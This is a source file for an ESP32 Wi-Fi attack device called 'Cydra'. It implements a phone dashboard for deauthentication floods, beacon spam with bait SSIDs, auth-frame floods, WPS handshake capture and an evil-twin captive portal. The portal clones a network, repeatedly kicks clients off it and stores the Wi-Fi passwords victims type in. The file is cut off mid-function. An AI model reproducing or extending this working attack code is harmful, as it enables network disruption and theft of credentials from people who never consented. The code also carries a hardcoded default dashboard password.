// webui.cpp - phone control panel for Cydra.
//
// The dashboard lives on port 8080 so the captive portal can own port 80 at
// the same time. Everything the device menu can do is reachable from here:
// scan, deauth, beacon, auth/probe loads, recon, portal test, credential test,
// WPS scan/capture, credentials, brightness, password and reboot.
//
// The portal takes over the soft-AP name while it runs, so the phone has to
// rejoin the cloned SSID and then open 192.168.4.1:8080 again. That is the
// price of a single radio; the dashboard stays up across the switch.

#include "webui.h"

#include <Arduino.h>
#include <DNSServer.h>
#include <Preferences.h>
#include <SD.h>
#include <SPI.h>
#include <WebServer.h>
#include <WiFi.h>
#include <esp_idf_version.h>
#include <esp_netif.h>
#include <esp_wifi.h>
#include <esp_wps.h>
#include <errno.h>
#include <lwip/sockets.h>
#include <string.h>
#include <vector>

#include "config.h"
#include "ui.h"
#include "wifi_tests.h"

namespace webui {
namespace {

// --------------------------------------------------------------------------
// shared state
// --------------------------------------------------------------------------
enum Mode {
  M_IDLE,
  M_DEAUTH_ALL,
  M_DEAUTH_AP,
  M_BEACON,
  M_AUTH,
  M_PROBE_LOAD,
  M_RECON_PROBE,
  M_RECON_CHAN,
  M_RECON_IDS,
  M_PORTAL
};

struct ScanEntry {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
  bool open;
};

struct Visitor {
  uint32_t ip;
  uint8_t os;
  uint32_t last;
  bool done;
};

struct WpsAp {
  char ssid[33];
  uint8_t bssid[6];
  uint8_t ch;
  int8_t rssi;
  uint8_t flags;
  bool selected;
};

Mode gMode = M_IDLE;
String gMsg = "idle";
uint32_t gStarted = 0;
uint16_t gSeq = 0;
uint16_t gBaitIdx = 0;
uint32_t gSent = 0;
uint8_t gTarget[6];
uint8_t gTargetCh = 6;
char gTargetSsid[33] = {0};

ScanEntry gScan[24];
int gScanCount = 0;
bool gScanPending = false;
String gScanErr;
bool gApOn = false;
UI *gUi = nullptr;
uint32_t gWpsScanT0 = 0;
uint8_t gWpsScanCh = 1;

volatile uint16_t gProbes = 0;
volatile uint16_t gDeauthFrames = 0;
volatile uint16_t gDisassocFrames = 0;
volatile uint16_t gChFrames[14] = {0};

// portal
bool gPortalOn = false;
bool gPortalWpa2 = false;
bool gControlApDown = false;
String gPortalSsid;
// Portal kick timing: poll the clone's softAP station list often, hammer
// broadcast/unicast while empty, and keep only a short handshake window.
const uint32_t kPortalStaPollMs = 25;      // 20-40 ms station-list poll
const uint32_t kPortalKickMs = 140;        // 120-180 ms empty-clone bursts
const uint32_t kPortalJoinedKickMs = 240;  // 200-300 ms unicast while occupied
const uint32_t kPortalJoinHoldMs = 450;    // 350-600 ms join-progress window
const uint8_t kPortalUnicastBudget = 2;    // small bursts keep HTTP responsive
uint16_t gPortalHits = 0;
uint32_t gPortalKicks = 0;
Visitor gVisitors[6];
int gVisitorCount = 0;
bool gPortalKick = true;
uint32_t gLastKick = 0;
uint32_t gPortalLastPoll = 0;
uint32_t gPortalJoinUntil = 0;
uint8_t gPortalCh = 0;
uint8_t gPortalBssid[6] = {0};
uint8_t gPortalOwnMac[6] = {0};
uint8_t gPortalStaMac[ESP_WIFI_MAX_CONN_NUM][6] = {{0}};
uint8_t gPortalStaCount = 0;
uint8_t gPortalSeenMac[12][6] = {{0}};
uint8_t gPortalSeenCount = 0;
// MACs guard-protected at the previous 25 ms poll, for join-progress edges.
uint8_t gPortalGuardMac[16][6] = {{0}};
uint8_t gPortalGuardCount = 0;
uint8_t gPortalKickCursor = 0;
bool gDnsOk = false;
uint32_t gDnsRetryAt = 0;
int8_t gPrevTxPower = 78;
bool gTxPowerSaved = false;
bool gRadioPrefsSaved = false;
wifi_ps_type_t gPrevSleep = WIFI_PS_NONE;
bool gPrevReconnect = true;
bool gPortalReq = false;
bool gPortalStopReq = false;
uint8_t gBeaconReq = 0;  // deferred /api/beacon: 0 none, 1 start, 2 stop
bool gDeauthAllReq = false;
int gDeauthReqIdx = -1;
bool gAuthReq = false;
bool gProbeReq = false;
uint8_t gReconReq = 0;
uint8_t gWpsReq = 0;     // deferred /api/wps: 0 none, 1 scan, 2 start, 3 stop
int gWpsReqIdx = 0;
uint8_t gCtlReq = 0;     // deferred radio ops: 1 stop, 2 stop+scan, 3 pt run, 4 pt clear
int gPortalReqIdx = 0;
int gPortalReqTwin = 0;
String gPortalReqKey;  // optional manual WPA2 passphrase for style 4
// Bounded FIFO of portal captures waiting for NVS: a failed save backs off
// without letting a later capture overwrite the pending one.
const int kPortalPendMax = 8;
struct PortalPendCred {
  String ssid;
  String pass;
  bool railed;
};
PortalPendCred gPortalPend[kPortalPendMax];
int gPortalPendHead = 0, gPortalPendCount = 0;
uint32_t gPortalPendAt = 0;
volatile bool gPortalStaEvent = false;
esp_netif_dns_info_t gPortalOldDns = {};
uint8_t gPortalOldDnsEnable = 1;
bool gPortalDnsSaved = false;
wifi_country_t gPortalOldCc = {};
bool gPortalCcSaved = false;
uint16_t gPortalOldInactive = 300;
bool gPortalInactiveSaved = false;

// screen effects driven from the phone panel
uint8_t gFx = 0;  // 0 off, 1 globe, 2 radar, 3 colour wash
bool gFxRestore = false;
float gFxAng = 0.0f;
int gFxStep = 0;
bool gSdOk = false;
uint32_t gStopAt = 0;

void waitBootRelease(uint32_t timeoutMs = 1500) {
  uint32_t start = millis();
  while (digitalRead(0) == LOW && (uint32_t)(millis() - start) < timeoutMs)
    delay(10);
}
String gPairCode;   // 4-digit code printed on the panel; the dashboard needs it
uint8_t gControlCh = 6;
uint8_t gDefaultApMac[6] = {0};
bool gDefaultMacValid = false;

SPIClass sdSPI(VSPI);

void sdUnmount() {
  SD.end();
  sdSPI.end();
  pinMode(5, OUTPUT);
  digitalWrite(5, HIGH);
  gSdOk = false;
}

bool sdCardAlive() {
  alignas(4) static uint8_t probe[512];
  if (SD.cardType() == CARD_NONE) return false;
  return SD.readRAW(probe, 0);
}

bool sdMount() {
  // Fresh probe every call: a pulled card must report absent immediately and
  // a card inserted after a failed mount must show up without a reboot.
  sdUnmount();
  sdSPI.begin(18, 19, 23, 5);
  static const uint32_t kSpeeds[] = {10000000, 4000000, 1000000};
  for (uint8_t i = 0; i < sizeof(kSpeeds) / sizeof(kSpeeds[0]); i++) {
    if (SD.begin(5, sdSPI, kSpeeds[i])) {
      gSdOk = true;
      return true;
    }
    SD.end();
  }
  sdSPI.end();
  pinMode(5, OUTPUT);
  digitalWrite(5, HIGH);
  gSdOk = false;
  return false;
}

// Canonical relative SD path: reject absolute paths, backslashes, NUL/control
// bytes, ".." segments and >200 chars; collapse "//", "." and trailing "/".
bool sdSanitizePath(const String &raw, String &out, bool allowEmpty) {
  const size_t n = raw.length();
  if (n > 200) return false;
  if (n && raw[0] == '/') return false;
  out = "";
  for (size_t i = 0; i < n;) {
    size_t j = i;
    while (j < n && raw[j] != '/') j++;
    String seg = raw.substring(i, j);
    for (size_t k = 0; k < seg.length(); k++) {
      uint8_t c = (uint8_t)seg[k];
      if (c == 0 || c == '\\' || c < 0x20 || c == 0x7f) return false;
    }
    if (seg == "..") return false;
    if (seg.length() && seg != ".") {
      if (out.length() + 1 + seg.length() > 200) return false;
      if (out.length()) out += '/';
      out += seg;
    }
    i = (j < n) ? j + 1 : n;
  }
  if (!allowEmpty && out.length() == 0) return false;
  return true;
}

bool sdIsBinaryByte(uint8_t c) {
  return c == 0 || c == 0x7f || (c < 0x20 && c != '\n' && c != '\r' && c != '\t');
}

struct SdEnt {
  String name;
  uint32_t size;
  bool dir;
};

char sdLowerAscii(char c) {
  return (c >= 'A' && c <= 'Z') ? (char)(c - 'A' + 'a') : c;
}

bool sdEntLess(const SdEnt &a, const SdEnt &b) {
  if (a.dir != b.dir) return a.dir;  // directories first
  const size_t na = a.name.length(), nb = b.name.length();
  const size_t n = na < nb ? na : nb;
  for (size_t i = 0; i < n; i++) {
    char ca = sdLowerAscii(a.name[i]), cb = sdLowerAscii(b.name[i]);
    if (ca != cb) return (uint8_t)ca < (uint8_t)cb;
  }
  if (na != nb) return na < nb;
  return strcmp(a.name.c_str(), b.name.c_str()) < 0;
}

String sdAsciiFilename(const String &path) {
  int slash = path.lastIndexOf('/');
  String base = slash >= 0 ? path.substring(slash + 1) : path;
  String out;
  for (size_t i = 0; i < base.length(); i++) {
    char c = base[i];
    bool ok = (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
              (c >= '0' && c <= '9') || c == '.' || c == '_' || c == '-' ||
              c == '+';
    out += ok ? c : '_';
  }
  if (!out.length()) out = "download.bin";
  return out;
}

uint16_t hsv(uint8_t h, uint8_t v) {
  uint8_t region = h / 43;
  uint8_t rem = (uint8_t)((h - region * 43) * 6);
  uint8_t up = v;
  uint8_t down = (uint8_t)(((uint16_t)v * (255 - rem)) / 255);
  uint8_t r = 0, g = 0, b = 0;
  switch (region) {
    case 0: r = up; g = down; break;
    case 1: r = down; g = up; break;
    case 2: g = up; b = down; break;
    case 3: g = down; b = up; break;
    case 4: r = down; b = up; break;
    default: r = up; b = down; break;
  }
  return ((uint16_t)(r & 0xF8) << 8) | ((uint16_t)(g & 0xFC) << 3) | (b >> 3);
}

void fxFrame(UI &ui) {
  TFT_eSPI &t = ui.tft();
  int W = t.width();
  int top = HEADER_H, bot = t.height() - FOOTER_H;
  int H = bot - top;
  if (gFx == 1) {
    t.fillRect(0, top, W, H, C_BG);
    for (int i = 0; i < 22; i++) {
      int x = (i * 97 + (int)(gFxAng * 11)) % W;
      int y = top + 2 + (i * 61) % (H - 4);
      t.drawPixel(x, y, t.color565(0, 36 + (i % 3) * 18, 0));
    }
    ui.globe(W / 2, top + H / 2, (W < H ? W : H) / 3 - 6, gFxAng, C_GREEN);
    gFxAng += 0.09f;
  } else if (gFx == 2) {
    int cx = W / 2, cy = top + H / 2, r = (W < H ? W : H) / 2 - 16;
    t.fillRect(0, top, W, H, C_BG);
    for (int i = 1; i <= 4; i++)
      t.drawCircle(cx, cy, r * i / 4, i == 4 ? C_GREEN_DIM : C_PANEL2);
    t.drawFastHLine(cx - r, cy, 2 * r, C_PANEL2);
    t.drawFastVLine(cx, cy - r, 2 * r, C_PANEL2);
    for (int k = 0; k < 20; k++) {
      float a = gFxAng - k * 0.045f;
      uint16_t c = k == 0 ? C_GREEN : (k < 7 ? C_GREEN_DIM : C_PANEL2);
      t.drawLine(cx, cy, cx + (int)(cosf(a) * r), cy + (int)(sinf(a) * r), c);
    }
    for (int i = 0; i < 3; i++) {
      float a = gFxAng * 0.7f + i * 2.1f;
      int rr = r / 3 + (i * 17) % (r * 2 / 3);
      t.fillCircle(cx + (int)(cosf(a) * rr), cy + (int)(sinf(a) * rr), 2,
                   i == 0 ? C_AMBER : C_GREEN);
    }
    gFxAng += 0.10f;
  } else if (gFx == 3) {
    int band = H / 12;
    for (int i = 0; i < 12; i++) {
      int y0 = top + i * band;
      int y1 = (i == 11) ? bot : top + (i + 1) * band;
      t.fillRect(0, y0, W, y1 - y0, hsv((uint8_t)(gFxStep * 3 + i * 12), 255));
    }
    for (int i = 0; i < 5; i++) {
      int x = (gFxStep * (3 + i) * 7) % W;
      int y = top + (gFxStep * (2 + i) * 5) % H;
      t.fillCircle(x, y, 6 + i * 3, C_BG);
    }
    gFxStep++;
  }
}


// credential test
enum PtState { PT_OFF, PT_RUN, PT_DONE };
PtState gPt = PT_OFF;
int gPtAp = 0;
int gPtKey = 0;
int gPtStarted = -1;
int gPtTried = 0;
int gPtOk = 0;
int gPtSkip = 0;
uint32_t gPtAt = 0;
String gPtLog;

// wps
enum WpsState { WPS_OFF, WPS_SCAN, WPS_RUN, WPS_DONE };
WpsState gWpsState = WPS_OFF;
WpsAp gWps[16];
int gWpsCount = 0;
portMUX_TYPE gWpsMux = portMUX_INITIALIZER_UNLOCKED;
String gWpsSsid;
uint8_t gWpsMsg = 0;
char gPkeHex[2 * 192 + 1] = {0};
char gPkrHex[2 * 192 + 1] = {0};
char gEnHex[2 * 32 + 1] = {0};
char gRnHex[2 * 32 + 1] = {0};
uint16_t gPkeLen = 0, gPkrLen = 0, gEnLen = 0, gRnLen = 0;
uint32_t gWpsAt = 0;

const long kFastMaxBody = 2048;
const size_t kFastHdrMax = 1536;
const uint32_t kFastReqDeadlineMs = 2000;

// Parse an already-buffered request through WebServer's normal parser without
// ever blocking on the socket.
class BufferedClient : public WiFiClient {
  const uint8_t *_buf;
  size_t _len, _pos;

 public:
  BufferedClient(const uint8_t *buf, size_t len)
      : _buf(buf), _len(len), _pos(0) {}
  int available() override { return _pos < _len ? (int)(_len - _pos) : 0; }
  int read() override { return _pos < _len ? (int)_buf[_pos++] : -1; }
  int read(uint8_t *dst, size_t n) override {
    if (!dst || !n || _pos >= _len) return 0;
    size_t avail = _len - _pos;
    if (n > avail) n = avail;
    memcpy(dst, _buf + _pos, n);
    _pos += n;
    return (int)n;
  }
  int peek() override { return _pos < _len ? (int)_buf[_pos] : -1; }
  uint8_t connected() override { return _pos < _len ? 1 : 0; }
  void flush() override {}
  void stop() override {}
};

// Stock WebServer parses on the first byte and its form reader busy-waits on a
// trickling body. Drain each request here under one total deadline (headers +
// capped body), validate framing, then hand the complete bytes to the parser.
class FastWebServer : public WebServer {
  enum Pump { P_WAIT, P_READY, P_BAD, P_TOOBIG, P_HDRTOO, P_TIMEOUT, P_MEM };

  bool _inHandle = false;
  uint8_t *_reqBuf = nullptr;
  size_t _reqLen = 0, _reqCap = 0, _reqNeed = 0;
  bool _hdrDone = false;

  size_t txBounded(const uint8_t *buf, size_t len) {
    if (!buf || !len) return 0;
    int fd = _currentClient.fd();
    if (fd < 0 || !_currentClient.connected()) return 0;
    uint32_t lastProgress = millis();
    size_t sent = 0;
    while (sent < len) {
      if (!_currentClient.connected()) break;
      int n = ::send(fd, buf + sent, len - sent, MSG_DONTWAIT);
      if (n > 0) {
        sent += (size_t)n;
        lastProgress = millis();
        continue;
      }
      if (n < 0 && errno != EAGAIN && errno != EWOULDBLOCK) break;
      if ((uint32_t)(millis() - lastProgress) >= 200) break;
      fd_set set;
      FD_ZERO(&set);
      FD_SET(fd, &set);
      struct timeval tv;
      tv.tv_sec = 0;
      tv.tv_usec = 10000;  // 10 ms slices; idle budget is 200 ms
      int r = ::select(fd + 1, nullptr, &set, nullptr, &tv);
      if (r < 0) break;
      yield();
    }
    return sent;
  }
  void rejectRequest(int code, const char *reason) {
    char hdr[128];
    int n = snprintf(hdr, sizeof(hdr),
                     "HTTP/1.1 %d %s\r\nConnection: close\r\n"
                     "Content-Length: 0\r\n\r\n",
                     code, reason);
    if (n > 0) txBounded((const uint8_t *)hdr, (size_t)n);
  }

  void freeReqBuf() {
    if (_reqBuf) {
      free(_reqBuf);
      _reqBuf = nullptr;
    }
    _reqLen = _reqCap = _reqNeed = 0;
    _hdrDone = false;
  }

  int headerEnd() const {
    for (size_t i = 0; i + 3 < _reqLen; i++) {
      if (_reqBuf[i] == '\r' && _reqBuf[i + 1] == '\n' &&
          _reqBuf[i + 2] == '\r' && _reqBuf[i + 3] == '\n')
        return (int)(i + 4);
    }
    return -1;
  }

  bool hdrIs(size_t a, size_t b, const char *lit) const {
    size_t n = strlen(lit);
    if (b - a != n) return false;
    for (size_t i = 0; i < n; i++) {
      uint8_t c = _reqBuf[a + i];
      if (c >= 'A' && c <= 'Z') c = (uint8_t)(c - 'A' + 'a');
      if (c != (uint8_t)lit[i]) return false;
    }
    return true;
  }

  // 0 ok, -1 malformed, -2 body too large.
  int parseHeaders(size_t hend) {
    size_t p = 0;
    while (p < hend && _reqBuf[p] != '\n') p++;
    if (p >= hend) return -1;
    p++;  // request line
    bool haveCl = false;
    long clen = 0;
    while (p < hend) {
      size_t e = p;
      while (e < hend && _reqBuf[e] != '\n') e++;
      size_t le = e;
      if (le > p && _reqBuf[le - 1] == '\r') le--;
      if (le == p) break;  // blank line ends headers
      if (_reqBuf[p] == ' ' || _reqBuf[p] == '\t') return -1;  // obs-fold
      size_t colon = p;
      while (colon < le && _reqBuf[colon] != ':') colon++;
      if (colon >= le) return -1;
      size_t ns = p, ne = colon;
      while (ne > ns && (_reqBuf[ne - 1] == ' ' || _reqBuf[ne - 1] == '\t')) ne--;
      if (ne == ns) return -1;
      size_t vs = colon + 1, ve = le;
      while (vs < ve && (_reqBuf[vs] == ' ' || _reqBuf[vs] == '\t')) vs++;
      while (ve > vs && (_reqBuf[ve - 1] == ' ' || _reqBuf[ve - 1] == '\t')) ve--;
      if (hdrIs(ns, ne, "transfer-encoding")) return -1;  // chunked unsupported
      if (hdrIs(ns, ne, "content-length")) {
        if (haveCl || vs >= ve) return -1;
        long v = 0;
        for (size_t k = vs; k < ve; k++) {
          uint8_t c = _reqBuf[k];
          if (c < '0' || c > '9') return -1;
          v = v * 10 + (c - '0');
          if (v > kFastMaxBody) return -2;
        }
        clen = v;
        haveCl = true;
      }
      p = e + 1;
    }
    _reqNeed = hend + (size_t)clen;
    _hdrDone = true;
    return 0;
  }

  Pump pumpRequest() {
    int fd = _currentClient.fd();
    if (fd < 0) return P_BAD;
    for (;;) {
      if (_hdrDone) {
        if (_reqLen >= _reqNeed) return P_READY;
      } else if (_reqLen >= kFastHdrMax) {
        return P_HDRTOO;
      }
      size_t want = _hdrDone ? (_reqNeed - _reqLen) : (kFastHdrMax - _reqLen);
      if (!want) return _hdrDone ? P_READY : P_HDRTOO;
      if (_reqLen + want > _reqCap) {
        size_t cap = _hdrDone ? _reqNeed : kFastHdrMax;
        uint8_t *nb = (uint8_t *)realloc(_reqBuf, cap);
        if (!nb) return P_MEM;
        _reqBuf = nb;
        _reqCap = cap;
      }
      int n = ::recv(fd, _reqBuf + _reqLen, want, MSG_DONTWAIT);
      if (n > 0) {
        _reqLen += (size_t)n;
        if (!_hdrDone) {
          int hend = headerEnd();
          if (hend < 0) continue;
          int h = parseHeaders((size_t)hend);
          if (h < 0) return h == -2 ? P_TOOBIG : P_BAD;
        }
        if (_hdrDone && _reqLen >= _reqNeed) return P_READY;
        continue;
      }
      if (n == 0) return P_BAD;
      if (errno == EAGAIN || errno == EWOULDBLOCK) return P_WAIT;
      return P_BAD;
    }
  }

 public:
  explicit FastWebServer(uint16_t port) : WebServer(port) {}
  ~FastWebServer() override { freeReqBuf(); }
  void close() override {
    freeReqBuf();
    _currentClient = WiFiClient();
    _currentUpload.reset();
    _currentRaw.reset();
    WebServer::close();
  }

  size_t _currentClientWrite(const char *b, size_t l) override {
    return txBounded((const uint8_t *)b, l);
  }
  size_t _currentClientWrite_P(PGM_P b, size_t l) override {
    return txBounded((const uint8_t *)b, l);
  }

  void handleClient() override {
    if (_inHandle) return;   // never re-enter from nested portal service
    _inHandle = true;
    if (_currentStatus == HC_NONE) {
      _currentClient = _server.available();
      if (!_currentClient) {
        _inHandle = false;
        return;
      }
      _currentStatus = HC_WAIT_READ;
      _statusChange = millis();
      freeReqBuf();
    }
    bool keep = false;
    if (_currentStatus == HC_WAIT_READ) {
      Pump p = pumpRequest();
      if (p == P_WAIT && !_currentClient.connected()) p = P_BAD;
      if (p == P_WAIT &&
          (uint32_t)(millis() - _statusChange) >= kFastReqDeadlineMs)
        p = P_TIMEOUT;
      if (p == P_READY) {
        BufferedClient bc(_reqBuf, _reqNeed);
        static_cast<Stream &>(bc).setTimeout(50);  // bound malformed reads
        if (_parseRequest(bc)) {
          freeReqBuf();  // args already copied; release before handler
          _contentLength = CONTENT_LENGTH_NOT_SET;
          _currentClient.setTimeout(1);
          _handleRequest();
        }
        freeReqBuf();
      } else if (p == P_WAIT) {
        keep = true;
      } else if (p == P_TOOBIG) {
        rejectRequest(413, "Payload Too Large");
      } else if (p == P_HDRTOO) {
        rejectRequest(431, "Request Header Fields Too Large");
      } else if (p == P_TIMEOUT) {
        rejectRequest(408, "Request Timeout");
      } else if (p == P_BAD) {
        rejectRequest(400, "Bad Request");
      } else if (p == P_MEM) {
        rejectRequest(500, "Out of Memory");
      }
    }
    if (!keep) {
      freeReqBuf();
      _currentClient = WiFiClient();   // drop after one request
      _currentStatus = HC_NONE;
      _currentUpload.reset();
      _currentRaw.reset();
    }
    _inHandle = false;
  }
};
FastWebServer server(8080);
FastWebServer portal(80);
DNSServer dns;

// --------------------------------------------------------------------------
// helpers
// --------------------------------------------------------------------------
String jsonEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  const size_t n = in.length();
  for (size_t i = 0; i < n; i++) {
    uint8_t c = (uint8_t)in[i];
    if (c == '"' || c == '\\') {
      out += '\\';
      out += (char)c;
    } else if (c == '\n') {
      out += "\\n";
    } else if (c < 0x20) {
      continue;
    } else if (c < 0x80) {
      out += (char)c;
    } else {
      // Validate UTF-8 (e.g. SSID bytes) so the JSON stays parseable on JS.
      int len = 0;
      if ((c & 0xE0) == 0xC0) len = 2;
      else if ((c & 0xF0) == 0xE0) len = 3;
      else if ((c & 0xF8) == 0xF0) len = 4;
      bool ok = len > 0 && i + (size_t)len <= n;
      if (ok) {
        uint32_t cp = c & (0xFF >> (len + 1));
        for (int k = 1; k < len; k++) {
          uint8_t b = (uint8_t)in[i + k];
          if ((b & 0xC0) != 0x80) { ok = false; break; }
          cp = (cp << 6) | (b & 0x3F);
        }
        if (ok && ((len == 2 && cp < 0x80) || (len == 3 && cp < 0x800) ||
                   (len == 4 && cp < 0x10000) || cp > 0x10FFFF ||
                   (cp >= 0xD800 && cp <= 0xDFFF)))
          ok = false;
      }
      if (ok) {
        out += in.substring(i, i + len);
        i += len - 1;
      } else {
        out += '?';
        while (i + 1 < n && ((uint8_t)in[i + 1] & 0xC0) == 0x80) i++;
      }
    }
  }
  return out;
}

bool parseUIntArg(const String &s, int &out) {
  if (!s.length() || s.length() > 5) return false;
  for (size_t i = 0; i < s.length(); i++)
    if (s[i] < '0' || s[i] > '9') return false;
  out = s.toInt();
  return true;
}

void randomMac(uint8_t *m) {
  m[0] = 0x02;
  for (int i = 1; i < 6; i++) m[i] = (uint8_t)esp_random();
}

// credstore lines are "ssid | pass". Escape '%' and '|' so the delimiter can
// never appear inside a field; decode them on the way back out.
String credEscape(const String &in) {
  String out;
  out.reserve(in.length() + 8);
  for (size_t i = 0; i < in.length(); i++) {
    char c = in[i];
    if (c == '%') out += "%25";
    else if (c == '|') out += "%7C";
    else if (c == '\n') out += "%0A";
    else if (c == '\r') out += "%0D";
    else out += c;
  }
  return out;
}

String credUnescape(const String &in) {
  String out;
  out.reserve(in.length());
  for (size_t i = 0; i < in.length(); i++) {
    if (in[i] == '%' && i + 2 < in.length()) {
      char a = in[i + 1], b = in[i + 2];
      if (a == '2' && b == '5') { out += '%'; i += 2; continue; }
      if (a == '7' && (b == 'C' || b == 'c')) { out += '|'; i += 2; continue; }
      if (a == '0' && (b == 'A' || b == 'a')) { out += '\n'; i += 2; continue; }
      if (a == '0' && (b == 'D' || b == 'd')) { out += '\r'; i += 2; continue; }
    }
    out += in[i];
  }
  return out;
}

// Split a raw credstore line into decoded fields.
bool credParseLine(const String &line, String &ssid, String &pass) {
  int sep = line.indexOf(" | ");
  if (sep < 0) {
    ssid = credUnescape(line);
    pass = "";
    return false;
  }
  ssid = credUnescape(line.substring(0, sep));
  pass = credUnescape(line.substring(sep + 3));
  return true;
}

bool saveCred(const String &ssid, const String &pass) {
  Preferences p;
  if (!p.begin("cydsavedLogins", false)) return false;
  String log = p.getString("log", "");
  log += credEscape(ssid) + " | " + credEscape(pass) + "\n";
  if (log.length() > 3500) {
    int cut = log.indexOf('\n', log.length() - 3000);
    log = cut >= 0 ? log.substring(cut + 1) : log.substring(log.length() - 3000);
  }
  bool ok = p.putString("log", log) == log.length();
  p.end();
  return ok;
}

void portalPendReset() {
  for (int i = 0; i < kPortalPendMax; i++) {
    gPortalPend[i].ssid = "";
    gPortalPend[i].pass = "";
    gPortalPend[i].railed = false;
  }
  gPortalPendHead = 0;
  gPortalPendCount = 0;
  gPortalPendAt = 0;
}

void portalPendPush(const String &ssid, const String &pass) {
  if (gPortalPendCount >= kPortalPendMax) {
    // Queue full after repeated NVS failures: keep the newest capture.
    PortalPendCred &old = gPortalPend[gPortalPendHead];
    old.ssid = "";
    old.pass = "";
    old.railed = false;
    gPortalPendHead = (gPortalPendHead + 1) % kPortalPendMax;
    gPortalPendCount--;
  }
  int idx = (gPortalPendHead + gPortalPendCount) % kPortalPendMax;
  gPortalPend[idx].ssid = ssid;
  gPortalPend[idx].pass = pass;
  gPortalPend[idx].railed = false;
  gPortalPendCount++;
}

// Run after the portal reply is on the wire so an NVS write never stalls /login.
void portalFlushPendingCred() {
  if (!gPortalPendCount) return;
  if (gPortalPendAt && (int32_t)(millis() - gPortalPendAt) < 0) return;
  while (gPortalPendCount) {
    PortalPendCred &pc = gPortalPend[gPortalPendHead];
    String ssid = pc.ssid;
    String pass = pc.pass;
    if (!pass.length()) {  // defensive: drop empty entries
      pc.ssid = "";
      pc.pass = "";
      pc.railed = false;
      gPortalPendHead = (gPortalPendHead + 1) % kPortalPendMax;
      gPortalPendCount--;
      continue;
    }
    bool saved = saveCred(ssid, pass);
    if (!pc.railed) {
      wifi_tests::railPush(ssid.c_str(), pass.c_str());
      pc.railed = true;
    }
    if (!saved) {
      gPortalPendAt = millis() + 1000;  // keep pending; retry once per second
      static uint32_t lastLog = 0;
      if ((uint32_t)(millis() - lastLog) >= 5000) {
        lastLog = millis();
        Serial.println("[PORTAL] cred save failed (NVS full?) - keeping pending");
      }
      return;
    }
    pc.ssid = "";
    pc.pass = "";
    pc.railed = false;
    gPortalPendHead = (gPortalPendHead + 1) % kPortalPendMax;
    gPortalPendCount--;
  }
  gPortalPendAt = 0;
}

String readWebPass() {
  Preferences p;
  String v = "cydra123";
  if (p.begin("cydweb", true)) {
    v = p.getString("pass", "cydra123");
    p.end();
  }
  while (v.length() < 8) v += '0';
  return v;
}

// --------------------------------------------------------------------------
// frame engines
// --------------------------------------------------------------------------
void IRAM_ATTR webSniffer(void *buf, wifi_promiscuous_pkt_type_t type) {
  if (type != WIFI_PKT_MGMT) return;
  const wifi_promiscuous_pkt_t *p = (const wifi_promiscuous_pkt_t *)buf;
  const uint8_t *f = p->payload;
  if (p->rx_ctrl.sig_len < 24) return;
  uint8_t st = (f[0] >> 4) & 0x0F;
  uint8_t typ = (f[0] >> 2) & 0x03;
  if (typ == 0 && st == 4) {
    if (gProbes < 60000) gProbes++;
  } else if (typ == 0 && st == 12) {
    if (gDeauthFrames < 60000) gDeauthFrames++;
  } else if (typ == 0 && st == 10) {
    if (gDisassocFrames < 60000) gDisassocFrames++;
  }
  int ch = p->rx_ctrl.channel;
  if (ch >= 1 && ch <= 13) gChFrames[ch]++;
}

void stopAll();

void reconStart(Mode m) {
  stopAll();
  wifi_tests::sniffStop();
  esp_wifi_set_promiscuous(false);
  wifi_promiscuous_filter_t flt = {};
  flt.filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT;
  esp_wifi_set_promiscuous_filter(&flt);
  esp_wifi_set_promiscuous_rx_cb(webSniffer);
  esp_wifi_set_promiscuous(true);
  gProbes = 0;
  gDeauthFrames = 0;
  gDisassocFrames = 0;
  memset((void *)gChFrames, 0, sizeof(gChFrames));
  gMode = m;
}

void sendAuthFrame() {
  uint8_t f[30] = {0xB0, 0x00, 0x00, 0x00};
  memset(f + 4, 0xFF, 6);
  uint8_t mac[6];
  randomMac(mac);
  memcpy(f + 10, mac, 6);
  memcpy(f + 16, mac, 6);
  f[22] = (uint8_t)(gSeq & 0xFF);
  f[23] = (uint8_t)(gSeq >> 8);
  gSeq += 0x10;
  f[24] = 0x00;
  f[25] = 0x00;
  f[26] = 0x01;
  f[27] = 0x00;
  f[28] = 0x00;
  f[29] = 0x00;
  esp_wifi_80211_tx(WIFI_IF_AP, f, sizeof(f), true);
}

const char *kBait[] = {
    // Arabic (16) - every entry fits the 32-byte SSID IE.
    "ماعندك نت شحاد", "شبكة الشحادين", "نت الفقراء", "اشرب مية",
    "قاعد اتصفح", "ماعندك نت مسكين", "فقير بدون نت", "بوس ايدي عشان نت",
    "ماعندك نتو", "ادفع اول", "ممنوع النت", "خدلك نت", "شبكة فقراء",
    "نت ببلاش", "اشترك ياحبيبي", "واي فاي مكسور",
    // English (18)
    "Free_WiFi", "FBI_VAN", "Pretty_Fly_For_A_WiFi", "Get_Your_Own_WiFi",
    "404_Not_Found", "Skynet_Global", "Not_A_Bomb", "Loading_Please_Wait",
    "Wu_Tang_LAN", "LAN_of_the_Dead", "Click_Here_For_Virus", "IP_Freely",
    "Nice_Try_FBI", "Totally_Legit_AP", "Free_WiFi_Trust_Me",
    "Router_McRouterface", "WiFi_Is_A_Myth", "Stop_Asking"};
const int kBaitCount = sizeof(kBait) / sizeof(kBait[0]);

// Stable BSSID per SSID: 40-bit FNV-1a fills bytes 1..5, byte 0 is the
// locally-administered unicast prefix (0x02), matching the device beacon pool.
static uint64_t beaconSsidHash(const char *s) {
  uint64_t h = 14695981039346656037ULL;
  while (*s) {
    h ^= (uint8_t)*s++;
    h *= 1099511628211ULL;
  }
  return h;
}

uint8_t curChannel();

void sendBeacon(const char *ssid, uint8_t ch) {
  uint64_t sh = beaconSsidHash(ssid);
  uint8_t src[6] = {0x02,
                    (uint8_t)(sh >> 32),
                    (uint8_t)(sh >> 24),
                    (uint8_t)(sh >> 16),
                    (uint8_t)(sh >> 8),
                    (uint8_t)sh};
  uint8_t f[128];
  uint8_t *p = f;
  *p++ = 0x80;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xFF, 6);  // broadcast DA
  p += 6;
  memcpy(p, src, 6);  // SA
  p += 6;
  memcpy(p, src, 6);  // BSSID
  p += 6;
  *p++ = (uint8_t)(gSeq & 0xFF);
  *p++ = (uint8_t)(gSeq >> 8);
  // TSF: microsecond clock, non-zero and strictly increasing per frame.
  static uint64_t sLastTsf = 0;
